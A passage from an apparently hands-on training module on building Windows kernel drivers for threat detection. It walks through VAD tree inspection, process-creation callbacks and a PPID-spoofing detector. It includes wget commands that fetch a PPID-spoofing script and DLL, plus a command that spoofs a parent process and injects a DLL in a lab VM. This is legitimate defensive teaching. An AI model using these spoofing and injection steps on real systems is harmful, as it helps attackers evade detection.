In case we encounter the "`Inf2Cat, signability test failed`" error, we need to navigate to the Inf2Cat parameters of our Visual Studio project, and set "`Use Local Time`" to `Yes`. This adds the `/uselocaltime` argument to the compilation parameters.

![NdisDriver Property Pages showing configuration for Active(Release) and Platform Active(x64). "Inf2Cat" is selected under Configuration Properties. "Use Local Time" is set to "Yes (/uselocaltime)." Options include "Run Inf2Cat" and "Windows Version List." "Apply" button is highlighted.](images/module-303-032.png)


#### /INTEGRITYCHECK

The [`/INTEGRITYCHECK`](https://learn.microsoft.com/en-us/cpp/build/reference/integritycheck-require-signature-check?view=msvc-170) linker option specifies that the digital signature of the binary image must be verified at load time, it is disabled by default.

In some cases, when building our own projects from scratch, we may need to manually add `/INTEGRITYCHECK` to the compilation settings in Visual Studio by going to the project properties and specifying it under the additional command line (Right Click on Project -> Project Properties -> Link -> Command Line -> Add `/INTEGRITYCHECK`). Projects within the `Kernel-Telemetry-Drivers` solution that require this flag are already correctly configured.

![NdisDriver Property Pages showing configuration for Active(Release) and Platform Active(x64). "Command Line" under "Linker" is selected. Displays linker options and additional option "/INTEGRITYCHECK." "Apply" button is highlighted.](images/module-303-031.png)

If you attempt to deploy a driver and `deploy.ps1` returns an "Access denied" error, it most likely means you need to enable `/INTEGRITYCHECK`.

#### In case you encounter a BSOD

During experimentation, it is possible to make mistakes and encounter a [Blue Screen of Death (BSOD)](https://en.wikipedia.org/wiki/Blue_screen_of_death), especially when dealing with undocumented concepts such as alternative system call handlers, where attention to some details will be required. This is the major drawback of kernel-mode drivers. 

It is important to note that drivers are modules that are `attached to the kernel`, in the same way that DLLs are attached to processes. If a driver performs invalid memory accesses, causes buffer overflows, dereferences null pointers, or corrupts kernel objects, `the kernel can no longer function reliably`. As a result, it stops and displays a blue screen with an error message.

If you encounter a BSOD, the best approach is to reset both machines, re-enable debug mode on the test machine, and then restart it to ensure debug mode takes effect.

![Questions section with targets: "10.129.x.x (ACADEMY-KERNELTELEM-DEV)" and "10.129.x.x (ACADEMY-KERNELTELEM-TEST)." Life left is 166 minutes. Options to add time, terminate, and reset targets are available.](images/module-303-030.png)

#### Documentation

This module aims to keep things very simple but is not a comprehensive driver programming course. For unclear concepts, please refer to the [Microsoft WDK Documentation](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/) for further clarification.


# The Virtual Address Descriptor (VAD) Tree
## Virtual Address Descriptors (VADs)

The `Virtual Address Descriptor (VAD)` tree is a kernel-level undocumented data structure that describes the ranges of virtual memory that are `used` by a process. It provides information about memory regions as they are visible to the process, including mapped files and dynamically linked libraries (DLLs) memory ranges.

The VAD tree is a [self-balancing binary search tree](https://en.wikipedia.org/wiki/Self-balancing_binary_search_tree), where each node represents a range of virtual addresses. Address ranges lower than a node's are stored in the left subtree, while higher ranges are in the right. VADs contain details about each memory region allocated by a process.

VADs are essential for both dynamic and forensic analysis. Tools like [Volatility](https://github.com/volatilityfoundation/volatility) include [modules](https://github.com/volatilityfoundation/volatility/wiki/Command-Reference#vadinfo) that rely on the VAD tree (such as `vadinfo`, `vadwalk`, `vadtree`, and `vaddump`) to help identify injection traces and anomalies, offering several detection opportunities. Throughout this module, we will show how this structure can be leveraged and integrated into defensive drivers to detect TTPs like process hollowing, code injection, and beaconing from different C2 tools.

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

Let's start by exploring some of the key components of this opaque kernel structure in WinDbg and the details it can reveal. We'll also need to understand how to access and work with the underlying VAD structures, as they will be crucial later when building our defensive drivers.

We take as an example a running `powershell.exe` process whose PID is `8616`:

```shell
2: kd> !process 0n8616 0

Searching for Process with Cid == 21a8
PROCESS ffff9308cd3830c0
    SessionId: 1  Cid: 21a8    Peb: 4daa916000  ParentCid: 1980
    DirBase: 166714000  ObjectTable: ffff8102dc0fc7c0  HandleCount: 951.
    Image: powershell.exe
```

In WinDbg, the `!vad` command displays the entries of the VAD tree for the specified process. It recursively walks through the tree starting from the root node. The address of the root can be found in the `VadRoot` member of the `EPROCESS` structure.

```shell
2: kd> dx ((_EPROCESS*)0xffff9308cd3830c0)->VadRoot

    [+0x000] Root             : 0xffff9308d1171140 [Type: _RTL_BALANCED_NODE *]
```

The `!vad` command takes the address of the VAD root as input and displays its entries. Each entry corresponds to a VAD, or `Virtual Address Descriptor`.

```shell
2: kd> !vad 0xffff9308d1171140

VAD             Level         Start             End              Commit
ffff9308c8868400  7           7ffe0           7ffe0               1 Private      READONLY           
ffff9308c8868590  6           7ffee           7ffee               1 Private      READONLY           
ffff9308c88687c0  5         4daa730         4daa7af              17 Private      READWRITE          
ffff9308c88685e0  7         4daa800         4daa9ff              23 Private      READWRITE          
ffff9308d031a8c0  6         4daad00         4daad7f              11 Private      READWRITE          
ffff9308d11b1e30  4         4daad80         4daadff               7 Private      READWRITE       

<SNIP>
```

Each entry corresponds to an [RTL_BALANCED_NODE](https://www.vergiliusproject.com/kernels/x64/windows-10/22h2/_RTL_BALANCED_NODE), a structure used to manage nodes in a self-balancing tree on Windows. These nodes can be interpreted as [\_MMVAD](https://www.vergiliusproject.com/kernels/x86/windows-10/22h2/_MMVAD) structures, which represent actual VAD entries and contain information describing the memory region associated with each entry.

```shell
2: kd> dx ((_MMVAD*)0xffff9308d14319c0)

    [+0x000] Core             [Type: _MMVAD_SHORT]
    [+0x040] u2               [Type: <anonymous-tag>]
    [+0x048] Subsection       : 0xffff9308c6b5cdc0 [Type: _SUBSECTION *]
    [+0x050] FirstPrototypePte : 0xffff8102c9006f90 [Type: _MMPTE *]
    [+0x058] LastContiguousPte : 0xffff8102c9006fc8 [Type: _MMPTE *]
    [+0x060] ViewLinks        [Type: _LIST_ENTRY]
    [+0x070] VadsProcess      : 0xffff9308cd3830c1 [Type: _EPROCESS *]
    [+0x078] u4               [Type: <anonymous-tag>]
    [+0x080] FileObject       : 0x0 [Type: _FILE_OBJECT *]

```

<div class="card bg-light mt-2">
    <div class="card-body">
        <p class="mb-0">
            As you may have noticed, this structure includes elements with no textual names other than <code>u2</code> and <code>u4</code>. These names describe the presence of a <code>union</code> at this location. This often occurs in structure definitions when substructures or subunions are included anonymously in a larger structure.
        </p>
    </div>
</div>

The `VadFlags` member, of type `MMVAD_FLAGS`, defines several fields that describe and control the behavior of a `Virtual Address Descriptor`. It includes members such as `Lock` and `LockContended` to manage synchronization and contention, `DeleteInProgress` to indicate if the VAD is being removed, and `NoChange` to block changes to the region. `VadType` identifies the type of the memory region that is described, `Protection` specifies its protection attributes. `PageSize` indicates the memory page size used, and `PrivateMemory` shows whether the region is private to the owning process. Below is an example for the VAD `ffff9308d14319c0`.

```shell
2: kd> dx ((_MMVAD*)0xffff9308d14319c0)->Core->u->VadFlags

    [+0x000 ( 0: 0)] Lock             : 0x0 [Type: unsigned long]
    [+0x000 ( 1: 1)] LockContended    : 0x0 [Type: unsigned long]
    [+0x000 ( 2: 2)] DeleteInProgress : 0x0 [Type: unsigned long]
    [+0x000 ( 3: 3)] NoChange         : 0x0 [Type: unsigned long]
    [+0x000 ( 6: 4)] VadType          : 0x2 [Type: unsigned long]
    [+0x000 (11: 7)] Protection       : 0x7 [Type: unsigned long]
    [+0x000 (17:12)] PreferredNode    : 0x0 [Type: unsigned long]
    [+0x000 (19:18)] PageSize         : 0x0 [Type: unsigned long]
    [+0x000 (20:20)] PrivateMemory    : 0x0 [Type: unsigned long]
```

The `Protection` member is one of the most relevant members given its description of [the memory protection](https://learn.microsoft.com/en-us/windows/win32/memory/memory-protection-constants) assigned to the described region. Howerver, note that the Protection field here represents a protection flag rather than a protection constant. Below is a table describing the most relevant protections and their corresponding flags:


| Protection Flag          | Flag Value |
|-------------------------|-----------|
| `PAGE_READONLY`           | `0x1`       |
| `PAGE_EXECUTE_READ`       | `0x3`       |
| `PAGE_READWRITE`          | `0x4`       |
| `PAGE_EXECUTE_READWRITE`  | `0x6`       |

The `StartingVpn` and `EndingVpn` fields in the `MMVAD` structure define the span of virtual pages associated with a VAD. `StartingVpn` marks the first Virtual Page Number (VPN) in the range, and `EndingVpn` indicates the last. Combined, they describe the continuous region of virtual memory that the VAD maps.

For the same VAD, the memory block ranges from the VPN ``0xff918730`` to the VPN ``0xff918737``:

```shell
2: kd> dx ((_MMVAD*)0xffff9308d14319c0)->Core.StartingVpn
<SNIP> : 0xff918730 [Type: unsigned long]

2: kd> dx ((_MMVAD*)0xffff9308d14319c0)->Core.EndingVpn
<SNIP> : 0xff918737 [Type: unsigned long]
```

We can reconstruct the aligned x64 address for modules and memory regions allocated or used by the process as follows. We extract the x64 VPN (here `0x7ff9f6540`), then shift it left by `12 bits`, which appends the 12 least significant bits back (equivalent to multiply by `0x1000`):

```shell
kd> dx (0x7ff9f6540 << 12),x
(0x7ff9f6540 << 12),x: 0x7ff9f6540000
```

The `Flags` member, of type `MMSECTION_FLAGS`, holds key bit fields that define the state and properties of the described memory region:

```shell
2: kd> dx ((_MMVAD*)0xffff9308d14319c0)->Subsection->ControlArea->u->Flags

    [+0x000 ( 0: 0)] BeingDeleted     : 0x0 [Type: unsigned int]
    [+0x000 ( 1: 1)] BeingCreated     : 0x0 [Type: unsigned int]
    [+0x000 ( 2: 2)] BeingPurged      : 0x0 [Type: unsigned int]
    [+0x000 ( 3: 3)] NoModifiedWriting : 0x0 [Type: unsigned int]
    [+0x000 ( 4: 4)] FailAllIo        : 0x0 [Type: unsigned int]
    [+0x000 ( 5: 5)] Image            : 0x1 [Type: unsigned int]
    [+0x000 ( 6: 6)] Based            : 0x0 [Type: unsigned int]
    [+0x000 ( 7: 7)] File             : 0x1 [Type: unsigned int]
    [+0x000 ( 8: 8)] AttemptingDelete : 0x0 [Type: unsigned int]
    [+0x000 ( 9: 9)] PrefetchCreated  : 0x0 [Type: unsigned int]
    [+0x000 (10:10)] PhysicalMemory   : 0x0 [Type: unsigned int]
    [+0x000 (11:11)] ImageControlAreaOnRemovableMedia : 0x0 [Type: unsigned int]
    <SNIP>
```

To determine if a VAD is linked to an image, such as a DLL, we can check the value of the `Image` flag found in the `Flags` member of the `ControlArea` structure.

In this case, the `Image` flag is set to `1`, indicating that the virtual memory region backed by a mapped image (such as an executable or DLL) in the process address space:

```shell
2: kd> dx ((_MMVAD*)0xffff9308d14319c0)->Subsection->ControlArea->u->Flags->Image

<SNIP> : 0x1 [Type: unsigned int]
```

If the VAD is linked to a mapped image file in a process's memory, the `FilePointer` member will point to the corresponding `file object`. This pointer holds the memory address of the file object, allowing to locate and access the associated file. The ``FilePointer`` member field can be expanded as follows for a VAD that is associated to an image:

```shell
2: kd> dx ((_MMVAD*)0xffff9308d14319c0)->Subsection->ControlArea->FilePointer

    [+0x000] Object           : 0xffff9308c6af2d4e [Type: void *]
    [+0x000 ( 3: 0)] RefCnt           : 0xe [Type: unsigned __int64]
    [+0x000] Value            : 0xffff9308c6af2d4e [Type: unsigned __int64]
```

To inspect the associated `FILE_OBJECT`, clear its least significant byte. The following command confirms the VAD maps to `psapi.dll`, with its path shown in the `Buffer` member:

```shell
2: kd> dx ((_FILE_OBJECT*)(((_MMVAD*)0xffff9308d14319c0)->Subsection->ControlArea->FilePointer.Object & 0xFFFFFFFFFFFFFFF0))->FileName

    [+0x000] Length           : 0x36 [Type: unsigned short]
    [+0x002] MaximumLength    : 0x36 [Type: unsigned short]
    [+0x008] Buffer           : 0xffff8102c8f26560 : "\Windows\System32\psapi.dll [Type: wchar_t *]
```

The `ExportedImageInformation` member describes the mapped executable image region, reporting here a maximum stack size of `262,144` bytes and an initial committed stack size of `4,096` bytes. Its `ImageCharacteristics` value of `0x2022` marks it as an `executable image`, the `DllCharacteristics` mask `0x4160` confirms `ASLR` and `NX` support, and the `Machine` field value `0x8664` indicates a 64-bit target architecture.

```shell
2: kd> dx ((_MMVAD*)0xffff9308d14319c0)->Subsection->ControlArea->Segment->u2.ImageInformation->ExportedImageInformation

    [+0x000] TransferAddress  : 0x7ff918731110 [Type: void *]
    [+0x008] ZeroBits         : 0x0 [Type: unsigned long]
    [+0x010] MaximumStackSize : 0x40000 [Type: unsigned __int64]
    [+0x018] CommittedStackSize : 0x1000 [Type: unsigned __int64]
    [+0x020] SubSystemType    : 0x3 [Type: unsigned long]
    [+0x024] SubSystemMinorVersion : 0x0 [Type: unsigned short]
    [+0x026] SubSystemMajorVersion : 0xa [Type: unsigned short]
    [+0x024] SubSystemVersion : 0xa0000 [Type: unsigned long]
    [+0x028] MajorOperatingSystemVersion : 0xa [Type: unsigned short]
    [+0x02a] MinorOperatingSystemVersion : 0x0 [Type: unsigned short]
    [+0x028] OperatingSystemVersion : 0xa [Type: unsigned long]
    [+0x02c] ImageCharacteristics : 0x2022 [Type: unsigned short]
    [+0x02e] DllCharacteristics : 0x4160 [Type: unsigned short]
    [+0x030] Machine          : 0x8664 [Type: unsigned short]
    [+0x032] ImageContainsCode : 0x1 [Type: unsigned char]
    [+0x033] ImageFlags       : 0x4 [Type: unsigned char]
	<SNIP>
```

One of the key fields in this structure is `TransferAddress`, which indicates the `entry point` address of a memory-mapped executable (e.g., a DLL). In the example below, we retrieve the entry point of the user-mode module `psapi.dll`, which is located at `0x7ff918731110`:

```shell
2: kd> dx ((_MMVAD*)0xffff9308d14319c0)->Subsection->ControlArea->Segment->u2.ImageInformation->ExportedImageInformation.TransferAddress

<SNIP> : 0x7ff918731110 [Type: void *]
```

The diagram below outlines `the sequence of VAD-related structures` we analyzed earlier. This structural flow will be important when implementing kernel drivers that rely on VAD data for detection. Pay particular attention to the structures marked in `red`, as they are `pointers` and not directly embedded within their parent structures.

![Diagram of a memory management structure. Includes nodes like RTL_BALANCED_NODE, MMVAD, Core, Subsection, and ControlArea. Shows relationships and attributes such as VadFlags, StartingVpn, EndingVpn, FilePointer, FileName, and ImageInformation. Highlights include Protection, Image, and TransferAddress.](images/module-303-033.png)

---

## Inspecting the VAD Tree With a Kernel Driver

The Windows kernel does not offer any dedicated functions for traversing a process's VAD tree, which, as previously mentioned, is a completely `undocumented structure`. Therefore, we must `manually` walk through the VAD tree by recursively iterating over its nodes.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>VadExplorer</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\VadExplorer.sln</code>) contains all the code demonstrated here.</p>
    </div>
</div>

Let's get to the heart of the matter and design our first driver. Its purpose will be to navigate and textually display the VAD tree of a running process. We'll choose the name `VadExplorer` for the Visual Studio solution.

<div class="card bg-light mt-2">
    <div class="card-body">
        <p class="mb-0">
            As mentioned at the start of this module, for simplicity's sake, the offsets used here to access the included data are coded in the kernel-mode version of the <code>utils.h</code> header file and match the Windows version of the test environment, which is <code>Windows 10 22H2</code>.
        </p>
    </div>
</div>

For each VAD entry, we'll display its `start and end VPNs`, its `entry point` if it describes an image memory range, its `memory protection`, the address of its `ControlArea`, and the `image file path` if applicable.

The `ExploreProcessVADTree` function recursively traverses the VAD tree starting from its `root`, following the same approach used earlier in WinDbg. The offsets and utility functions like `NullifyLastDigit` and `GetProtectionString` are defined in the `utils.h` header file. As their names suggest, `NullifyLastDigit` clears the least significant digit of an address, and `GetProtectionString` returns the memory protection level as a human-readable string:

```cpp
#include "utils.h"

BOOLEAN ExploreProcessVADTree(RTL_BALANCED_NODE* Node, int depth, PEPROCESS Process) {

    if (Node == NULL) {
        return FALSE;
    }

    PMMVAD Vad = (PMMVAD)Node;
    if (Vad == NULL || !MmIsAddressValid(Vad)) {
        DbgPrint("%*sInvalid VAD Node address: %p\n", depth * 2, "", Vad);
        return FALSE;
    }

    for (int i = 0; i < depth; i++) {
        if (i == depth - 1) {
            DbgPrint("|-- ");
        }
        else {
            DbgPrint("|   ");
        }
    }

    _SUBSECTION* subsectionAddr = (_SUBSECTION*)*(PVOID*)((PUCHAR)Vad + SUBSECTION_OFFSET);
    PVOID ControlAreaAddr = NULL;
    _SEGMENT* segmentAddr = NULL;
    PVOID* entryPoint = NULL;
    WCHAR* fileName = L"None"; 

    if (MmIsAddressValid(subsectionAddr)) {
        ControlAreaAddr = *(PVOID*)(((PUCHAR)subsectionAddr + CONTROL_AREA_OFFSET));

        if (MmIsAddressValid(ControlAreaAddr)) {
            segmentAddr = *(_SEGMENT**)(((PUCHAR)ControlAreaAddr + SEGMENT_OFFSET));

            if (MmIsAddressValid(segmentAddr)) {
                PVOID filePointer = (PVOID*)((PUCHAR)ControlAreaAddr + FILE_POINTER_OFFSET);
                PVOID fileObjectPointer = *(PVOID*)filePointer;

                FILE_OBJECT* fileObject = (FILE_OBJECT*)NullifyLastDigit((ULONG64)fileObjectPointer);
                if (MmIsAddressValid(fileObject)) {
                    fileName = fileObject->FileName.Buffer;
                }

                entryPoint = (PVOID*)((PUCHAR)segmentAddr + ENTRY_POINT_OFFSET);
            }
        }
    }

    DbgPrint("Vad: 0x%p | Start: 0x%08x | End: 0x%08x | Entry Point: 0x%p | Protection: %s | Control Area: 0x%p | File name: %ws\n",
        Vad,
        (ULONG64)Vad->StartingVpn,
        (ULONG64)Vad->EndingVpn,
        MmIsAddressValid(entryPoint) ? *entryPoint : NULL,
        GetProtectionString((int)((_MMVAD_FLAGS*)((PUCHAR)Vad + PROTECTION_OFFSET))->Protection),
        ControlAreaAddr,
        fileName
    );

    ExploreProcessVADTree(Node->Left, depth + 1, Process);
    ExploreProcessVADTree(Node->Right, depth + 1, Process);

    return FALSE;
}
```

On the `TEST` machine, we start a simple process such as `powershell.exe` and retrieve its PID:

```powershell
PS C:\> $pid
9980
```

The `DriverEntry` function serves as the equivalent of the `main` function for drivers, it is the driver's entry point. You will also notice the use of the `UNREFERENCED_PARAMETER` macro, which informs the compiler that a function parameter is intentionally unused. Simply assume that this macro is required for any function parameters you do not intend to use.

In this driver's entry point, we resolve the target process's `EPROCESS` object using its PID using [`PsLookupProcessByProcessId`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntifs/nf-ntifs-pslookupprocessbyprocessid), compute the VAD root address with `VAD_ROOT_OFFSET`, validate it, and then pass it to `ExploreProcessVADTree` for recursive parsing. An unload routine (`DriverUnload`) logs when the driver is unloaded:

```cpp
extern "C" NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {

    UNREFERENCED_PARAMETER(DriverObject);
    UNREFERENCED_PARAMETER(RegistryPath);

    DbgPrint("[*] VAD Explorer Driver loaded !\n");

    HANDLE processId = (HANDLE)9980;
    PEPROCESS eProcess = NULL;

    NTSTATUS status = PsLookupProcessByProcessId(processId, &eProcess);

    if (!NT_SUCCESS(status)) {
        DbgPrint("[X] PsLookupProcessByProcessId failed !\n");
        return status;
    }

    _RTL_AVL_TREE* VadRoot;
    VadRoot = (_RTL_AVL_TREE*)((PUCHAR)eProcess + VAD_ROOT_OFFSET);

    if (!MmIsAddressValid(VadRoot))
    {
        DbgPrint("Invalid VadRoot address: %p\n", VadRoot);
        return STATUS_FAILED_DRIVER_ENTRY;
    }

    ExploreProcessVADTree(VadRoot->BalancedRoot, 0, eProcess);

	DriverObject->DriverUnload = [](PDRIVER_OBJECT DriverObject) {
		UNREFERENCED_PARAMETER(DriverObject);
		DbgPrint("[*] VAD Explorer Driver unloaded !\n");
		};

    return STATUS_SUCCESS;
}
```

To compile the driver, right-click on its Visual Studio project and select "Build", then wait a few seconds for the build process to complete.

![Code editor interface with a dropdown menu under "Build" highlighted. Options include Run Build Insights, Rebuild, Deploy, Clean, View, Analyze and Code Cleanup, Project Only, and Retarget Projects. Code snippet visible in the background.](images/module-303-034.png)

Once compiled, we deploy the driver to the testing environment using the `deploy.ps1` script, and we don't forget to enable debugging output on the WinDbg side with the command `ed KD_DEFAULT_MASK 0xFF` so that we can see the output of the driver as it will display, in a textual form, the content of the PowerShell's VAD tree.

```powershell
PS C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers> .\deploy.ps1 VadExplorer
```

Next, the WinDbg output displays a clear tree representation of the VAD structure for the running `powershell.exe` process, reflecting its memory layout at the moment the driver was loaded.

![Debugging interface showing a command window with virtual address descriptor (VAD) details, including start and end addresses, entry points, and protection types. PowerShell window on the left displays the command $pid with output 3620. Debugger status indicates "BUSY Debuggee is running...".](images/module-303-035.png)

Now that we have seen how to parse and navigate the VAD tree, which can be quite very large in some cases, let's move on to another important concept that will also be useful, and that we will combine to VAD exploration when certain events are triggered: `Kernel Callback Objects`.


# Process Creation Notification Callback

The first type of kernel callback we'll implement handles notifications for `process creation and termination`. We'll start by setting up a callback function that is automatically triggered whenever a process is `created` or `terminated`. This mechanism will then serve as the foundation for building proof-of-concept defensive drivers that `detect and respond to simple TTPs leveraging process-related activity`.

There are two possible callback function prototypes for process notifications. The simpler one takes three parameters: `ParentId`, which is the PID of the Parent Process (PPID); `ProcessId`, the PID of the process being tracked; and a `Create` boolean that indicates the event type. If `Create` is `true`, the process has just been created; if `false`, the process has been terminated.

This first type of callback function can be registered with [`PsSetCreateProcessNotifyRoutine`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-pssetcreateprocessnotifyroutine):

```cpp
PCREATE_PROCESS_NOTIFY_ROUTINE PcreateProcessNotifyRoutine;

void PcreateProcessNotifyRoutine(
  [in] HANDLE ParentId,
  [in] HANDLE ProcessId,
  [in] BOOLEAN Create
)
```

The second type of callback can be registered using the [`PsSetCreateProcessNotifyRoutineEx`](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-pssetcreateprocessnotifyroutineex) function. This `extended` version provides a richer set of information through a `PEPROCESS` pointer and a `PCREATE_PROCESS_NOTIFY_INFO` structure. To use it, the driver must be compiled with the `/INTEGRITYCHECK` flag enabled.

<div class="card bg-light mt-2">
    <div class="card-body">
        <p class="mb-0">
            On Visual Studio, <code>/INTEGRITYCHECK</code> can be enabled via <code> Right Click on Project -> Project Properties → Linker → Command Line -> Additional Options → Add <code>/INTEGRITYCHECK</code></code>.
        </p>
    </div>
</div>


This definition exposes three parameters: `Process`, which is a pointer to the `EPROCESS` structure of the newly created process; `ProcessID`, which is the PID of the process; and `CreateInfo`, which is a structure of type [PS_CREATE_NOTIFY_INFO](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/ns-ntddk-_ps_create_notify_info). 

```cpp
VOID CreateProcessNotifyEx(
  _Inout_  PEPROCESS              Process,
  _In_     HANDLE                 ProcessId,
  _In_opt_ PPS_CREATE_NOTIFY_INFO CreateInfo
);
```

The [PS_CREATE_NOTIFY_INFO](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/ns-ntddk-_ps_create_notify_info) structure offers detailed context about a process creation event. It includes the structure’s `Size` and a `Flags` field with several bit indicators, such as `FileOpenNameAvailable` (whether the executable name is retrievable) and `IsSubsystemProcess`. The `ParentProcessId` identifies the parent process ID (PPID), while `CreatingThreadId`, of type `CLIENT_ID` contains both the creating thread ID and its associated process ID. 

`FileObject` points to the `FILE_OBJECT` representing the executable file. `ImageFileName` and `CommandLine` are pointers to `UNICODE_STRING` structures holding the executable name and the command line, respectively. Finally, `CreationStatus` returns the result of the creation request as an `NTSTATUS` value.

```cpp
typedef struct _PS_CREATE_NOTIFY_INFO {
  SIZE_T              Size;
  union {
    ULONG Flags;
    struct {
      ULONG FileOpenNameAvailable : 1;
      ULONG IsSubsystemProcess : 1;
      ULONG Reserved : 30;
    };
  };
  HANDLE              ParentProcessId;
  CLIENT_ID           CreatingThreadId;
  struct _FILE_OBJECT *FileObject;2
  PCUNICODE_STRING    ImageFileName;
  PCUNICODE_STRING    CommandLine;
  NTSTATUS            CreationStatus;
} PS_CREATE_NOTIFY_INFO, *PPS_CREATE_NOTIFY_INFO;
```

Next, we'll look at how these callback functions and the information they provide can be used to design simple IOC detection techniques.

---

## Parent Process ID (PPID) Spoofing

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

---

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>PPIDMonitor</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\PPIDMonitor.sln</code>) contains all the code demonstrated here.</p>
    </div>
</div>


The first TTP we'll focus on detecting is a well-known evasion method aimed at misleading analysts and automated security tools: [Parent Process ID (PPID) Spoofing](https://www.ired.team/offensive-security/defense-evasion/parent-process-id-ppid-spoofing). To demonstrate this technique, we'll use the `ppid-spoofing.ps1` script from the [ppid-spoofing](https://github.com/WithSecureLabs/ppid-spoofing) repository by `@WithSecureLabs`.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            PPID Spoofing is categorized by the MITRE ATT&CK framework as sub-technique 
            <a href="https://attack.mitre.org/techniques/T1134/004/">T1134.004</a> 
            under the Access Token Manipulation technique 
            <a href="https://attack.mitre.org/techniques/T1134/">T1134</a>, 
            associated with the Defense Evasion and Privilege Escalation tactics.
        </p>
    </div>
</div>


If needed, we can download the required files from the URLs mentioned below: 

```powershell
PS C:\> wget https://raw.githubusercontent.com/WithSecureLabs/ppid-spoofing/refs/heads/master/PPID-Spoof.ps1 -O PPID-Spoof.ps1

PS C:\> wget https://github.com/Xacone/MessageBoxDLL/raw/refs/heads/main/x64/Debug/MessageBoxDLL.dll -o messagebox.dll
```

However, this is already downloaded on the target VM (`ACADEMY-KERNELTELEM-TEST`).

<u>Within the target (VM), we can locate the compiled sample program, and tools at the following paths:</u>

- **PPID-Spoof**: `C:\Kernel-Telemetry-Test\Artifacts\PPID-Spoof.ps1`
- **MessageBox.DLL**: `C:\Kernel-Telemetry-Test\Artifacts\messagebox.dll`
- **ApcQueueInject.exe**: `C:\Kernel-Telemetry-Test\Artifacts\ApcQueueInject.exe`

In the following example, we want the process `ApcQueueInject.exe` to appear as if it was spawned by `OneDrive.exe` whose PID is `5112`. Since the script requires a DLL to inject into the new process, we can use `MessageBox.dll` as shown below:

```powershell
PS C:\> . C:\Kernel-Telemetry-Test\Artifacts\PPID-Spoof.ps1

PS C:\> PPID-Spoof -ppid 9020 -spawnto "C:\Kernel-Telemetry-Test\Artifacts\ApcQueueInject.exe" -dllpath C:\Kernel-Telemetry-Test\Artifacts\messagebox.dll

Process C:\Kernel-Telemetry-Test\Artifacts\ApcQueueInject.exe is spawned with pid  5112
```

Once the command is run, the new process will appear to have `OneDrive.exe` as its parent, which can mislead analysts or security tools. By spoofing the parent, the process gains an appearance of `legitimacy` through association with a trusted application.

![Task manager view showing processes: explorer.exe, SecurityHealthSystray.exe, vmtoolsd.exe, OneDrive.exe (PID 9020), and its child ApcQueueInject.exe (PID 5112). Also listed are powershell.exe (PID 3248), cmd.exe, and multiple conhost.exe instances.](images/module-303-036.png)

However, this IOC is easily detectable and serves as a good example for our first defensive driver proof of concept based on kernel callbacks.

To achieve this, we need our callback to provide access to the `PS_CREATE_NOTIFY_INFO` structure, which includes the `CreatingThreadId` member of type `CLIENT_ID`. 

```shell
0: kd> dt _CLIENT_ID

nt!_CLIENT_ID
   +0x000 UniqueProcess    : Ptr64 Void
   +0x008 UniqueThread     : Ptr64 Void
```

This structure provides both the process ID and thread ID that initiated the creation of the new process. In normal cases, when a process is created by a user (not through a command line), `its PPID defaults to the PID of explorer.exe`. However, if launched via a command prompt or `PowerShell`, the PPID will instead reflect the console’s process ID.

Thus, all we have to do is compare the claimed PPID contained in `ParentProcessId` with the real parent process ID from `CreatingThread.ClientId.UniqueProcess`. If they differ, it indicates potential `PPID spoofing`.

The callback will log the claimed and real PPIDs, the image name, and the command line. If spoofing is detected, the process is terminated.

<div class="card bg-light mt-2">
    <div class="card-body">
        <p class="mb-0">
            Remember to enable <code>/INTEGRITYCHECK</code> in your build settings in order to support this extended callback prototype.
        </p>
    </div>
</div>

<div class="card bg-light mt-2">
    <div class="card-body">
        <p class="mb-0">
            Note that the <code>TerminateProcess</code> function is defined in the <code>utils.h</code> header and takes the target process's PID as its argument.
        </p>
    </div>
</div>

Below is the definition of our callback function.

```cpp
#include "utils.h"

void PcreateProcessNotifyRoutineEx(
	PEPROCESS Process,
	HANDLE ProcessId,
	PPS_CREATE_NOTIFY_INFO CreateInfo
)
{
	UNREFERENCED_PARAMETER(Process);
	UNREFERENCED_PARAMETER(ProcessId);

	if (CreateInfo) {

		DbgPrint("\n[*] Parent Process ID : %d\n"
			"[*] Process ID of Creating Thread: %d\n"
			"[*] Image File Name: %wZ\n"
			"[*] Command Line: %wZ\n",
			CreateInfo->ParentProcessId,
			CreateInfo->CreatingThreadId.UniqueProcess,
			CreateInfo->ImageFileName,
			CreateInfo->CommandLine
		);
		
	  	// Checking if claimed PPID is equal to the PID of the thread that created the process
		if (CreateInfo->ParentProcessId != CreateInfo->CreatingThreadId.UniqueProcess) {
			DbgPrint("\t[!] PPID Spoofing Detected !\n"
				"\t[*] Killing Process ...\n"
			);
			if (TerminateProcess(ProcessId) == STATUS_SUCCESS) {
				DbgPrint("\t[+] Process Killed\n");
			}
			else {
				DbgPrint("\t[-] Failed to kill process\n");
			}
		}
	}
}
```

We then specify in the `DriverEntry` and `DriverUnload` functions that we want to subscribe to callbacks for process creation and termination notifications using the `PsSetCreateProcessNotifyRoutineEx` function.

```cpp
extern "C" VOID DriverUnload(
	PDRIVER_OBJECT DriverObject
)
{
	UNREFERENCED_PARAMETER(DriverObject);

